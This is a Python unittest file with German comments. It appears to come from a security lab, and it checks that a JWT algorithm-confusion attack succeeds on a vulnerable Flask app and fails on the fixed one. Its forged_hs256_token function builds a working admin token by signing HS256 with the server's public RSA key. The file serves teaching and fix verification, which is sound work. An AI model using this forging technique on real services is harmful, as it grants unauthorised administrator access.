"""Prueft: Der Angriff klappt in vulnerable.py und scheitert in fixed.py.

Start in diesem Ordner: python -m unittest -v
"""
import base64
import hashlib
import hmac
import json
import unittest

import fixed
import vulnerable
from common import COOKIE, PUBLIC_KEY

GOOD = {"username": "wiener", "password": "lab-wiener-passwort"}


def b64(data):
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode()


def forged_hs256_token():
    """Angriff: Token mit HS256 signieren und dabei den OEFFENTLICHEN
    Schluessel als HMAC-Geheimnis benutzen. Den kennt jeder (siehe /jwks).

    Von Hand gebaut, weil PyJWT sich weigert, einen oeffentlichen Schluessel
    als HMAC-Geheimnis zu verwenden. Burps JWT Editor hat diese Sperre nicht.
    """
    header = b64(json.dumps({"alg": "HS256", "typ": "JWT"}).encode())
    payload = b64(json.dumps({"username": "admin"}).encode())
    signing_input = f"{header}.{payload}"
    sig = b64(hmac.new(PUBLIC_KEY.encode(), signing_input.encode(), hashlib.sha256).digest())
    return f"{signing_input}.{sig}"


def admin_status(module, token):
    client = module.app.test_client()
    client.set_cookie(COOKIE, token)
    return client.get("/admin").status_code


class NormalUse(unittest.TestCase):
    def test_login_and_admin_block(self):
        for module in (vulnerable, fixed):
            with self.subTest(module.__name__):
                client = module.app.test_client()
                client.post("/login", data=GOOD)
                page = client.get("/").get_data(as_text=True)
                self.assertIn("Angemeldet als <strong>wiener", page)
                self.assertEqual(client.get("/admin").status_code, 403)

    def test_real_admin_login_works(self):
        """Ein echtes, mit RS256 signiertes admin-Token wird ueberall akzeptiert."""
        for module in (vulnerable, fixed):
            with self.subTest(module.__name__):
                client = module.app.test_client()
                client.post("/login", data={"username": "admin",
                                            "password": "lab-admin-passwort"})
                self.assertEqual(client.get("/admin").status_code, 200)


class Attacks(unittest.TestCase):
    def test_algorithm_confusion(self):
        self.assertEqual(admin_status(vulnerable, forged_hs256_token()), 200)
        self.assertEqual(admin_status(fixed, forged_hs256_token()), 403)


if __name__ == "__main__":
    unittest.main()
